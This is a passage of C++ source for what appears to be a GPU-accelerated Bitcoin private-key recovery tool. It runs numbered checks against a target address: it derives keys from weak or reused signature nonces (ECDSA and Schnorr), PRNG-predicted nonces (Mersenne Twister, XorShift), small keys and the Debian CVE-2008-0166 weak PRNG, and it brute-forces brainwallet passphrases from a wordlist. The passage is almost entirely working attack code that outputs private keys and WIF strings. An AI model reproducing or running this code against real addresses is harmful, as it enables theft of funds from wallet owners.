        outputs[i] = mt_temper_word(mt_state[i]);

    // --- Collect valid (unmatched) signatures for key recovery -------------
    std::set<int> matched_idxs;
    for (auto& m : matched) matched_idxs.insert(m.sig_idx);

    std::vector<const SigRow*> test_sigs;
    for (size_t i = 0; i < sigs.size(); i++) {
        if (matched_idxs.count((int)i)) continue;
        if (sigs[i].r.size() == 64 && sigs[i].s.size() == 64 && !sigs[i].z.empty())
            test_sigs.push_back(&sigs[i]);
    }
    // Fallback: also try matched sigs themselves
    if (test_sigs.empty()) {
        for (size_t i = 0; i < sigs.size(); i++) {
            if (sigs[i].r.size() == 64 && sigs[i].s.size() == 64 && !sigs[i].z.empty())
                test_sigs.push_back(&sigs[i]);
        }
    }
    if (test_sigs.empty())
        return make_result(26, "K_FROM_MT", "k da Mersenne Twister", false);

    // --- For each k candidate, compute d and batch-check -------------------
    std::vector<std::string> d_candidates;
    std::set<std::string>    d_seen;

    for (uint32_t g = 0; g + 8 <= MT_N_W; g += 8) {
        u256 k_val = {};
        for (int w = 0; w < 8; w++) k_val[w] = outputs[g + w];
        if (u256_is_zero(k_val))                    continue;
        if (u256_cmp(k_val, SECP256K1_N) >= 0)     continue;

        for (const SigRow* sig : test_sigs) {
            std::string d_hex = mt_recover_d(*sig, k_val);
            if (d_hex.empty()) continue;
            if (d_seen.insert(d_hex).second)
                d_candidates.push_back(d_hex);
        }
    }

    if (d_candidates.empty())
        return make_result(26, "K_FROM_MT", "k da Mersenne Twister", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, d_candidates);
    if (!bwr.privkey_hex.empty()) {
        return make_result(26, "K_FROM_MT", "k da Mersenne Twister",
                           true, bwr.privkey_hex, bwr.privkey_wif,
                           bwr.pubkey_compressed,
                           "k da MT19937 nonce prediction");
    }
    return make_result(26, "K_FROM_MT", "k da Mersenne Twister", false);
}

// ============================================================================
// 29 — K_EQUALS_NEG_Z: nonce k = -z mod n
// Formula: k*s = z + r*d, with k = -z:
//   -z*s = z + r*d  =>  r*d = -(s+1)*z  =>  d = -(s+1)*z * r^{-1} mod n
// ============================================================================
static VulnResult check_k_equals_neg_z(const std::string& address,
                                        const std::vector<SigRow>& sigs) {
    static u256 ZERO = {0,0,0,0,0,0,0,0};
    static u256 ONE  = {0,0,0,0,0,0,0,1};
    std::vector<std::string> candidates;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        // s_plus_1 = (s + 1) mod n
        u256 s_plus_1;
        addmod_n(s_val, ONE, s_plus_1);
        if (u256_is_zero(s_plus_1)) continue;

        // sp1_z = (s+1)*z mod n
        u256 sp1_z;
        mulmod_n(s_plus_1, z_val, sp1_z);

        // neg_sp1_z = -(s+1)*z mod n
        u256 neg_sp1_z;
        submod_n(ZERO, sp1_z, neg_sp1_z);

        // inv_r = r^{-1} mod n
        u256 inv_r;
        invmod_n(r_val, inv_r);

        // d = neg_sp1_z * inv_r mod n
        u256 d_cand;
        mulmod_n(neg_sp1_z, inv_r, d_cand);
        if (u256_is_zero(d_cand)) continue;

        candidates.push_back(u256_to_hex(d_cand));
    }
    if (candidates.empty())
        return make_result(29, "K_EQUALS_NEG_Z", "k=-z mod n", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        return make_result(29, "K_EQUALS_NEG_Z", "k=-z mod n", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed,
                           "k=-z mod n: nonce=negated sighash (GPU batch)");
    }
    return make_result(29, "K_EQUALS_NEG_Z", "k=-z mod n", false);
}

// ============================================================================
// 30 — K_EQUALS_NEG_D: nonce k = -d mod n
// Formula: s*k = z + r*d, with k = -d:
//   s*(-d) = z + r*d  =>  -d*(s+r) = z  =>  d = -z * (s+r)^{-1} mod n
// ============================================================================
static VulnResult check_k_equals_neg_d(const std::string& address,
                                        const std::vector<SigRow>& sigs) {
    static u256 ZERO = {0,0,0,0,0,0,0,0};
    std::vector<std::string> candidates;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        // s_plus_r = (s + r) mod n
        u256 s_plus_r;
        addmod_n(s_val, r_val, s_plus_r);
        if (u256_is_zero(s_plus_r)) continue;

        // inv_spr = (s+r)^{-1} mod n
        u256 inv_spr;
        invmod_n(s_plus_r, inv_spr);

        // neg_z = -z mod n
        u256 neg_z;
        submod_n(ZERO, z_val, neg_z);

        // d = -z * (s+r)^{-1} mod n
        u256 d_cand;
        mulmod_n(neg_z, inv_spr, d_cand);
        if (u256_is_zero(d_cand)) continue;

        candidates.push_back(u256_to_hex(d_cand));
    }
    if (candidates.empty())
        return make_result(30, "K_EQUALS_NEG_D", "k=-d mod n", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        return make_result(30, "K_EQUALS_NEG_D", "k=-d mod n", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed,
                           "k=-d mod n: nonce=negated privkey (GPU batch)");
    }
    return make_result(30, "K_EQUALS_NEG_D", "k=-d mod n", false);
}

// ============================================================================
// 31 — R_EQUALS_S: anomaly check — r == s (same value in hex)
// No key recovery: flag the anomaly.
// ============================================================================
static VulnResult check_r_equals_s(const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        if (row.r.size() != 64 || row.s.size() != 64) continue;
        if (row.r == row.s) {
            VulnResult res;
            res.vuln_id     = 31;
            res.vuln_key    = "R_EQUALS_S";
            res.vuln_name   = "R=S Anomaly";
            res.enabled     = true;
            res.implemented = true;
            res.found       = true;
            res.note        = "R=S Anomaly: r==s in txid=" + row.txid.substr(0,16) + "... input=" + std::to_string(row.input_idx);
            return res;
        }
    }
    return make_result(31, "R_EQUALS_S", "R=S Anomaly", false);
}

// ============================================================================
// 32 — K_FROM_R: nonce k = r (the r value itself is the nonce)
// Formula: s*k = z + r*d, with k = r:
//   s*r = z + r*d  =>  r*d = s*r - z  =>  d = s - z*r^{-1} mod n
// ============================================================================
static VulnResult check_k_from_r(const std::string& address,
                                   const std::vector<SigRow>& sigs) {
    std::vector<std::string> candidates;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        // inv_r = r^{-1} mod n
        u256 inv_r;
        invmod_n(r_val, inv_r);

        // z_rinv = z * r^{-1} mod n
        u256 z_rinv;
        mulmod_n(z_val, inv_r, z_rinv);

        // d = s - z*r^{-1} mod n
        u256 d_cand;
        submod_n(s_val, z_rinv, d_cand);
        if (u256_is_zero(d_cand)) continue;

        candidates.push_back(u256_to_hex(d_cand));
    }
    if (candidates.empty())
        return make_result(32, "K_FROM_R", "k=r (nonce=r)", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        return make_result(32, "K_FROM_R", "k=r (nonce=r)", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed,
                           "k=r: nonce equals r value (GPU batch)");
    }
    return make_result(32, "K_FROM_R", "k=r (nonce=r)", false);
}

// ============================================================================
// 33 — S_EQUALS_R_INV: anomaly check — s * r ≡ 1 mod n
// No key recovery: flag the anomaly.
// ============================================================================
static VulnResult check_s_equals_r_inv(const std::vector<SigRow>& sigs) {
    static u256 ONE = {0,0,0,0,0,0,0,1};
    for (const auto& row : sigs) {
        if (row.r.size() != 64 || row.s.size() != 64) continue;
        u256 r_val, s_val;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        u256 product;
        mulmod_n(s_val, r_val, product);
        if (u256_cmp(product, ONE) == 0) {
            VulnResult res;
            res.vuln_id     = 33;
            res.vuln_key    = "S_EQUALS_R_INV";
            res.vuln_name   = "s=r^-1 Anomaly";
            res.enabled     = true;
            res.implemented = true;
            res.found       = true;
            res.note        = "S_EQUALS_R_INV: s*r==1 mod n in txid=" + row.txid.substr(0,16) + "... input=" + std::to_string(row.input_idx);
            return res;
        }
    }
    return make_result(33, "S_EQUALS_R_INV", "s=r^-1 Anomaly", false);
}

// ============================================================================
// 34 — BRAINWALLET_SHA1: privkey = SHA1(passphrase) padded to 32 bytes
// ============================================================================
// GPU-batch: CPU computes SHA1 hash per phrase, GPU verifies all EC points at once.
static VulnResult check_brainwallet_sha1(const std::string& address) {
    const std::string wordlist_path = "RS3_FILE_FUND/brainwallet_wordlist.txt";
    std::ifstream wl(wordlist_path);
    if (!wl.is_open())
        return make_result(34, "BRAINWALLET_SHA1", "Brainwallet SHA1", false);

    std::vector<std::string> candidates, phrases;
    std::string phrase;
    while (std::getline(wl, phrase)) {
        while (!phrase.empty() && (phrase.back()=='\r'||phrase.back()=='\n')) phrase.pop_back();
        if (phrase.empty()) continue;
        uint8_t sha1_out[20]; unsigned int sha1_len = 20;
        EVP_Digest(phrase.c_str(), phrase.size(), sha1_out, &sha1_len, EVP_sha1(), nullptr);
        char hex[65]; hex[64] = 0;
        // Variant 0: left-pad  (12 zero bytes || 20 SHA1 bytes)
        uint8_t k0[32] = {}; memcpy(k0 + 12, sha1_out, 20);
        for (int j=0;j<32;j++) snprintf(hex+2*j,3,"%02x",k0[j]);
        candidates.emplace_back(hex, 64); phrases.push_back(phrase);
        // Variant 1: right-pad (20 SHA1 bytes || 12 zero bytes)
        uint8_t k1[32] = {}; memcpy(k1, sha1_out, 20);
        for (int j=0;j<32;j++) snprintf(hex+2*j,3,"%02x",k1[j]);
        candidates.emplace_back(hex, 64); phrases.push_back(phrase);
    }
    if (candidates.empty())
        return make_result(34, "BRAINWALLET_SHA1", "Brainwallet SHA1", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note;
        for (size_t i = 0; i < candidates.size(); i++)
            if (candidates[i] == bwr.privkey_hex) { note = "SHA1 passphrase=\"" + phrases[i] + "\""; break; }
        return make_result(34, "BRAINWALLET_SHA1", "Brainwallet SHA1",
                           true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(34, "BRAINWALLET_SHA1", "Brainwallet SHA1", false);
}

// ============================================================================
// 35 — BRAINWALLET_MD5: privkey = MD5(passphrase) padded to 32 bytes
// ============================================================================
// GPU-batch: CPU computes MD5 hash per phrase, GPU verifies all EC points at once.
static VulnResult check_brainwallet_md5(const std::string& address) {
    const std::string wordlist_path = "RS3_FILE_FUND/brainwallet_wordlist.txt";
    std::ifstream wl(wordlist_path);
    if (!wl.is_open())
        return make_result(35, "BRAINWALLET_MD5", "Brainwallet MD5", false);

    std::vector<std::string> candidates, phrases;
    std::string phrase;
    while (std::getline(wl, phrase)) {
        while (!phrase.empty() && (phrase.back()=='\r'||phrase.back()=='\n')) phrase.pop_back();
        if (phrase.empty()) continue;
        uint8_t md5_out[16]; unsigned int md5_len = 16;
        EVP_Digest(phrase.c_str(), phrase.size(), md5_out, &md5_len, EVP_md5(), nullptr);
        char hex[65]; hex[64] = 0;
        // Variant 0: left-pad  (16 zero bytes || 16 MD5 bytes)
        uint8_t k0[32] = {}; memcpy(k0 + 16, md5_out, 16);
        for (int j=0;j<32;j++) snprintf(hex+2*j,3,"%02x",k0[j]);
        candidates.emplace_back(hex, 64); phrases.push_back(phrase);
        // Variant 1: right-pad (16 MD5 bytes || 16 zero bytes)
        uint8_t k1[32] = {}; memcpy(k1, md5_out, 16);
        for (int j=0;j<32;j++) snprintf(hex+2*j,3,"%02x",k1[j]);
        candidates.emplace_back(hex, 64); phrases.push_back(phrase);
    }
    if (candidates.empty())
        return make_result(35, "BRAINWALLET_MD5", "Brainwallet MD5", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note;
        for (size_t i = 0; i < candidates.size(); i++)
            if (candidates[i] == bwr.privkey_hex) { note = "MD5 passphrase=\"" + phrases[i] + "\""; break; }
        return make_result(35, "BRAINWALLET_MD5", "Brainwallet MD5",
                           true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(35, "BRAINWALLET_MD5", "Brainwallet MD5", false);
}

// ============================================================================
// 36 — BRAINWALLET_HMAC: privkey = HMAC-SHA256(passphrase, "Bitcoin seed")
// ============================================================================
// GPU-batch: CPU computes HMAC-SHA256("Bitcoin seed", phrase), GPU verifies EC.
static VulnResult check_brainwallet_hmac(const std::string& address) {
    const std::string wordlist_path = "RS3_FILE_FUND/brainwallet_wordlist.txt";
    std::ifstream wl(wordlist_path);
    if (!wl.is_open())
        return make_result(36, "BRAINWALLET_HMAC", "Brainwallet HMAC-SHA256", false);

    static const uint8_t SEED[] = "Bitcoin seed";
    std::vector<std::string> candidates, phrases;
    std::string phrase;
    while (std::getline(wl, phrase)) {
        while (!phrase.empty() && (phrase.back()=='\r'||phrase.back()=='\n')) phrase.pop_back();
        if (phrase.empty()) continue;
        uint8_t hmac_out[32]; unsigned int hmac_len = 32;
        HMAC(EVP_sha256(), SEED, 12,
             (const uint8_t*)phrase.c_str(), phrase.size(), hmac_out, &hmac_len);
        char hex[65]; hex[64] = 0;
        for (int j=0;j<32;j++) snprintf(hex+2*j,3,"%02x",hmac_out[j]);
        candidates.emplace_back(hex, 64); phrases.push_back(phrase);
    }
    if (candidates.empty())
        return make_result(36, "BRAINWALLET_HMAC", "Brainwallet HMAC-SHA256", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note;
        for (size_t i = 0; i < candidates.size(); i++)
            if (candidates[i] == bwr.privkey_hex) { note = "HMAC-SHA256 passphrase=\"" + phrases[i] + "\""; break; }
        return make_result(36, "BRAINWALLET_HMAC", "Brainwallet HMAC-SHA256",
                           true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(36, "BRAINWALLET_HMAC", "Brainwallet HMAC-SHA256", false);
}

// ============================================================================
// 37 — BRAINWALLET_ELECTRUM: Electrum v1 passphrase hashing
// ============================================================================
// GPU-batch: CPU computes SHA256(phrase||phrase) per Electrum v1, GPU verifies EC.
static VulnResult check_brainwallet_electrum(const std::string& address) {
    const std::string wordlist_path = "RS3_FILE_FUND/brainwallet_wordlist.txt";
    std::ifstream wl(wordlist_path);
    if (!wl.is_open())
        return make_result(37, "BRAINWALLET_ELECTRUM", "Brainwallet Electrum v1", false);

    std::vector<std::string> candidates, phrases;
    std::string phrase;
    while (std::getline(wl, phrase)) {
        while (!phrase.empty() && (phrase.back()=='\r'||phrase.back()=='\n')) phrase.pop_back();
        if (phrase.empty()) continue;
        std::string dbl = phrase + phrase;  // Electrum v1: SHA256(phrase || phrase)
        uint8_t sha256_out[32];
        brainwallet_sha256((const uint8_t*)dbl.c_str(), dbl.size(), sha256_out);
        char hex[65]; hex[64] = 0;
        for (int j=0;j<32;j++) snprintf(hex+2*j,3,"%02x",sha256_out[j]);
        candidates.emplace_back(hex, 64); phrases.push_back(phrase);
    }
    if (candidates.empty())
        return make_result(37, "BRAINWALLET_ELECTRUM", "Brainwallet Electrum v1", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note;
        for (size_t i = 0; i < candidates.size(); i++)
            if (candidates[i] == bwr.privkey_hex) { note = "Electrum v1 passphrase=\"" + phrases[i] + "\""; break; }
        return make_result(37, "BRAINWALLET_ELECTRUM", "Brainwallet Electrum v1",
                           true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(37, "BRAINWALLET_ELECTRUM", "Brainwallet Electrum v1", false);
}

// ============================================================================
// 38 — K_FROM_XORSHIFT: XorShift32 PRNG nonce brute force (GPU, seed ∈ [1, 2^32-1])
// Limitato alle prime 3 firme valide: se il nonce era XorShift32 basta 1 firma per trovarlo.
// Tentare tutte le N firme moltiplica il tempo N× senza beneficio.
// ============================================================================
static VulnResult check_k_from_xorshift(const std::string& address,
                                          const std::vector<SigRow>& sigs) {
    int tried = 0;
    for (const auto& row : sigs) {
        if (row.r.size() != 64 || row.s.size() != 64 || row.z.empty()) continue;
        BrainwalletResult bwr = cuda_k_xorshift(address, row.r, row.s, row.z);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "XorShift32 seed trovato; txid=" + row.txid.substr(0,16) + "...";
            return make_result(38, "K_FROM_XORSHIFT", "k da XorShift PRNG",
                               true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
        }
        if (++tried >= 3) break;  // max 3 firme: riduce tempo da N× a 3×
    }
    return make_result(38, "K_FROM_XORSHIFT", "k da XorShift PRNG", false);
}

// ============================================================================
// 39 — PRIVKEY_SMALL: brute-force d in [1, 2^20] per unique pubkey
// ============================================================================
// GPU-accelerated via cuda_k_sequential algebraic trick:
// Set r = s = pubkey_x and z = 0.  When GPU finds k with x(k·G) == pubkey_x,
// d_recovered = (s·k - z) · r⁻¹ = (pubkey_x · k) · pubkey_x⁻¹ = k.
// Since the actual private key d satisfies d·G = pubkey → x(d·G) = pubkey_x,
// k = d is found and verified against target_address on GPU.
static VulnResult check_privkey_small(const std::string& address,
                                       const std::vector<SigRow>& sigs) {
    std::set<std::string> seen_pubkeys;
    for (const auto& row : sigs) {
        if (row.pubkey.size() == 66)
            seen_pubkeys.insert(row.pubkey);
    }
    if (seen_pubkeys.empty())
        return make_result(39, "PRIVKEY_SMALL", "Privkey Piccola d<2^20", false);

    for (const auto& pubkey : seen_pubkeys) {
        std::string x_hex   = pubkey.substr(2, 64); // x-coordinate of compressed pubkey
        std::string z_zero(64, '0');
        // r = s = pubkey_x  →  d_recovered = k  →  GPU verifies k·G against target_address
        BrainwalletResult bwr = cuda_k_sequential(address, x_hex, x_hex, z_zero, 1u << 20);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "d piccola in [1,2^20]; pubkey=" + pubkey.substr(0,16) + "...";
            return make_result(39, "PRIVKEY_SMALL", "Privkey Piccola d<2^20",
                               true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
        }
    }
    return make_result(39, "PRIVKEY_SMALL", "Privkey Piccola d<2^20", false);
}

// ============================================================================
// 40 — DEBIAN_WEAK_KEY: CVE-2008-0166 — Debian OpenSSL broken PRNG
// Simulates the vulnerable PRNG (only PID 1..32767 as entropy)
// Generates ~32767 candidate private keys, then GPU-verifies all at once.
// ============================================================================
static VulnResult check_debian_weak_key(const std::string& address,
                                         const std::vector<SigRow>& /*sigs*/) {
    // The Debian OpenSSL bug: ssleay_rand_add() was effectively disabled,
    // leaving only getpid() as entropy. State = MD5-based with initial zeros.
    // For each PID, we reproduce the first 32 bytes of RAND_bytes output.
    // Pattern: two sequential MD5 calls seeded by (zeros||pid_bytes||counter)
    std::vector<std::string> candidates;
    candidates.reserve(65536);
    char hex[65]; hex[64] = 0;

    for (int pid = 1; pid <= 32767; pid++) {
        uint8_t pid_buf[4] = {
            (uint8_t)(pid & 0xff), (uint8_t)((pid >> 8) & 0xff), 0, 0
        };
        // Simulate Debian broken PRNG:
        // Block 0: MD5(md_state(16 zero bytes) || pid_buf(4) || counter_0(4 zero bytes))
        uint8_t input0[24] = {};
        memcpy(input0 + 16, pid_buf, 4);  // pid at offset 16
        uint8_t blk0[16];
        EVP_Digest(input0, 24, blk0, nullptr, EVP_md5(), nullptr);

        // Block 1: MD5(blk0 || pid_buf || counter_1)
        uint8_t input1[24];
        memcpy(input1, blk0, 16);
        memcpy(input1 + 16, pid_buf, 4);
        input1[20] = 1; input1[21] = input1[22] = input1[23] = 0;
        uint8_t blk1[16];
        EVP_Digest(input1, 24, blk1, nullptr, EVP_md5(), nullptr);

        // Candidate private key: blk0 || blk1 (32 bytes)
        uint8_t privkey[32];
        memcpy(privkey, blk0, 16);
        memcpy(privkey + 16, blk1, 16);
        for (int j = 0; j < 32; j++) snprintf(hex + 2*j, 3, "%02x", privkey[j]);
        candidates.emplace_back(hex, 64);
    }

    if (candidates.empty())
        return make_result(40, "DEBIAN_WEAK_KEY", "Debian Weak Key (CVE-2008-0166)", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "Debian CVE-2008-0166; privkey=" + bwr.privkey_hex.substr(0,16) + "...";
        return make_result(40, "DEBIAN_WEAK_KEY", "Debian Weak Key (CVE-2008-0166)",
                           true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(40, "DEBIAN_WEAK_KEY", "Debian Weak Key (CVE-2008-0166)", false);
}

// ============================================================================
// 41 — SAME_K_DIFF_HASHTYPE: same R but different sighash_type → nonce reuse
// ============================================================================
static VulnResult check_same_k_diff_hashtype(const std::string& address,
                                              const std::vector<SigRow>& sigs) {
    // Map lowercase r hex -> first sig index
    std::map<std::string, int> r_map;
    for (int i = 0; i < (int)sigs.size(); i++) {
        const auto& row = sigs[i];
        if (row.r.size() != 64 || row.s.size() != 64 || row.z.empty()) continue;

        auto it = r_map.find(row.r);
        if (it != r_map.end()) {
            const auto& first = sigs[it->second];
            if (first.sighash_type != row.sighash_type) {
                // Same R, different sighash_type: nonce reuse across hash types
                RecoveredKey rk = recover_from_nonce_reuse(
                    address, first.pubkey,
                    first.txid, first.input_idx,
                    row.txid,   row.input_idx,
                    first.r,
                    first.s, first.z,
                    row.s,   row.z);
                if (!rk.privkey_hex.empty()) {
                    std::string note = rk.note.empty()
                        ? ("SAME_K_DIFF_HASHTYPE: sighash_type " +
                           std::to_string(first.sighash_type) + " vs " +
                           std::to_string(row.sighash_type))
                        : rk.note;
                    return make_result(41, "SAME_K_DIFF_HASHTYPE", "Same k Diff HashType",
                                       true, rk.privkey_hex, rk.privkey_wif, rk.pubkey, note);
                }
                // Nonce reuse detected but recovery failed
                return make_result(41, "SAME_K_DIFF_HASHTYPE", "Same k Diff HashType",
                                   true, "", "", first.pubkey,
                                   "SAME_K_DIFF_HASHTYPE: R duplicato, sighash_type diverso, recovery fallita");
            }
        } else {
            r_map[row.r] = i;
        }
    }
    return make_result(41, "SAME_K_DIFF_HASHTYPE", "Same k Diff HashType", false);
}

// ============================================================================
// 42 — SCHNORR_NONCE_REUSE: stessa k/R in 2+ firme Schnorr → recupero chiave
// Schnorr: s = k + z*d (mod n)  →  d = (s1 - s2) * (z1 - z2)^{-1} mod n
// ============================================================================
static VulnResult check_schnorr_nonce_reuse(const std::string& address,
                                              const std::vector<SigRow>& sigs) {
    // Collect Schnorr sigs: sighash_type == 0x00 AND r.size()==64 AND z non-empty
    // We use sighash_type==0x00 as a proxy for Schnorr since ECDSA uses 0x01+
    std::vector<const SigRow*> schnorr_sigs;
    for (const auto& row : sigs) {
        if (row.sighash_type == 0x00 && row.r.size() == 64 && row.s.size() == 64)
            schnorr_sigs.push_back(&row);
    }

    // Detect duplicate R values
    std::map<std::string, const SigRow*> r_map;
    for (const auto* sig : schnorr_sigs) {
        auto it = r_map.find(sig->r);
        if (it != r_map.end()) {
            // Nonce reuse found: same R in two Schnorr sigs
            const SigRow* s1 = it->second;
            const SigRow* s2 = sig;
            if (s1->z.empty() || s2->z.empty()) {
                return make_result(42, "SCHNORR_NONCE_REUSE", "Schnorr Nonce Reuse",
                    true, "", "", "", "duplicate R in Schnorr sigs (no z → recovery skipped)");
            }
            // Schnorr key recovery: d = (s1 - s2) * (z1 - z2)^{-1} mod n
            BN_CTX* ctx = BN_CTX_new();
            BIGNUM* bn_s1   = BN_new(); BN_hex2bn(&bn_s1, s1->s.c_str());
            BIGNUM* bn_s2   = BN_new(); BN_hex2bn(&bn_s2, s2->s.c_str());
            BIGNUM* bn_z1   = BN_new(); BN_hex2bn(&bn_z1, s1->z.c_str());
            BIGNUM* bn_z2   = BN_new(); BN_hex2bn(&bn_z2, s2->z.c_str());
            BIGNUM* bn_n    = BN_new();
            BN_hex2bn(&bn_n, "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141");

            BIGNUM* ds     = BN_new(); // s1 - s2 mod n
            BIGNUM* dz     = BN_new(); // z1 - z2 mod n
            BIGNUM* dz_inv = BN_new();
            BIGNUM* d_bn   = BN_new();

            BN_mod_sub(ds, bn_s1, bn_s2, bn_n, ctx);
            BN_mod_sub(dz, bn_z1, bn_z2, bn_n, ctx);
            BN_mod_inverse(dz_inv, dz, bn_n, ctx);
            BN_mod_mul(d_bn, ds, dz_inv, bn_n, ctx);

            char* d_hex_str = BN_bn2hex(d_bn);
            std::string d_hex = d_hex_str ? std::string(d_hex_str) : "";
            OPENSSL_free(d_hex_str);
            BN_free(bn_s1); BN_free(bn_s2); BN_free(bn_z1); BN_free(bn_z2);
            BN_free(bn_n); BN_free(ds); BN_free(dz); BN_free(dz_inv); BN_free(d_bn);
            BN_CTX_free(ctx);

            // Pad to 64 hex chars and lowercase
            for (auto& c : d_hex) c = (char)tolower((unsigned char)c);
            while (d_hex.size() < 64) d_hex = "0" + d_hex;

            BrainwalletResult bwr = brainwallet_from_privkey_hex(address, d_hex);
            if (!bwr.privkey_hex.empty()) {
                std::string note = "Schnorr nonce reuse; txid1=" + s1->txid.substr(0,12) +
                                   "... txid2=" + s2->txid.substr(0,12) + "...";
                return make_result(42, "SCHNORR_NONCE_REUSE", "Schnorr Nonce Reuse",
                    true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
            }
        } else {
            r_map[sig->r] = sig;
        }
    }
    return make_result(42, "SCHNORR_NONCE_REUSE", "Schnorr Nonce Reuse", false);
}

// ============================================================================
// #43: PADDING_ORACLE — DER anomaly + CBC/PKCS7 padding pattern detection
// ============================================================================

static VulnResult check_padding_oracle(const std::vector<SigRow>& sigs) {
    // Check r and s for PKCS7-style padding bytes and non-canonical DER patterns.
    // PKCS7 padding: last N bytes all equal N (N in 1..16, i.e. 01..10 hex).
    // Non-canonical: r or s has redundant leading zero bytes (DER sign byte issue).
    int found_count = 0;
    std::string note_detail;

    for (size_t i = 0; i < sigs.size(); i++) {
        const auto& sig = sigs[i];
        if (sig.r.size() != 64 || sig.s.size() != 64) continue;

        // Parse r and s as 32 bytes
        auto h2b = [](const std::string& h) -> std::vector<uint8_t> {
            std::vector<uint8_t> b;
            for (size_t j = 0; j+1 < h.size(); j+=2)
                b.push_back((uint8_t)((std::isxdigit(h[j])?(h[j]<='9'?h[j]-'0':tolower(h[j])-'a'+10):0)<<4 |
                            (std::isxdigit(h[j+1])?(h[j+1]<='9'?h[j+1]-'0':tolower(h[j+1])-'a'+10):0)));
            return b;
        };
        auto r_bytes = h2b(sig.r);
        auto s_bytes = h2b(sig.s);
        if (r_bytes.size() != 32 || s_bytes.size() != 32) continue;

        // PKCS7 check: last byte of r is 0x01..0x10 and last N bytes are all equal
        auto pkcs7_check = [](const std::vector<uint8_t>& b) -> bool {
            uint8_t pad = b.back();
            if (pad == 0 || pad > 16) return false;
            for (size_t k = b.size() - pad; k < b.size(); k++)
                if (b[k] != pad) return false;
            return true;
        };

        bool r_pad = pkcs7_check(r_bytes);
        bool s_pad = pkcs7_check(s_bytes);

        // Non-canonical leading zero: r starts with 0x00 followed by byte < 0x80
        // (in DER, 0x00 prefix is only valid if next byte >= 0x80)
        bool r_noncanon = (r_bytes[0] == 0x00 && r_bytes[1] < 0x80);
        bool s_noncanon = (s_bytes[0] == 0x00 && s_bytes[1] < 0x80);

        if (r_pad || s_pad || r_noncanon || s_noncanon) {
            found_count++;
            if (found_count == 1) {
                char buf[128];
                snprintf(buf, sizeof(buf), "sig#%zu: %s%s%s%s",
                    i+1,
                    r_pad ? "R=PKCS7-pad " : "",
                    s_pad ? "S=PKCS7-pad " : "",
                    r_noncanon ? "R=noncanon " : "",
                    s_noncanon ? "S=noncanon " : "");
                note_detail = buf;
            }
        }
    }

    if (found_count > 0) {
        char note[256];
        snprintf(note, sizeof(note),
            "PADDING_ORACLE: %d firma/e con DER anomalie/PKCS7. %s",
            found_count, note_detail.c_str());
        return make_result(43, "PADDING_ORACLE", "Padding Oracle (DER/CBC)",
            true, "", "", "", note);
    }
    return make_result(43, "PADDING_ORACLE", "Padding Oracle (DER/CBC)", false);
}

// ============================================================================
// #44: GAUSS_JACOBI — key recovery from signature pairs with consecutive nonces
// d = (z_j*s_i - z_i*s_j - delta*s_i*s_j) * (r_i*s_j - r_j*s_i)^{-1} mod n
// ============================================================================

static VulnResult check_gauss_jacobi(const std::string& address,
                                      const std::vector<SigRow>& sigs) {
    if (sigs.size() < 2) return make_result(44, "GAUSS_JACOBI", "Gauss-Jacobi Method", false);

    BN_CTX* ctx = BN_CTX_new();
    BIGNUM* bn_n = BN_new();
    BN_hex2bn(&bn_n, "FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141");

    // Try first 6 sigs for pairs (limit combinatorial explosion)
    size_t max_sigs = std::min(sigs.size(), (size_t)6);

    for (size_t i = 0; i < max_sigs; i++) {
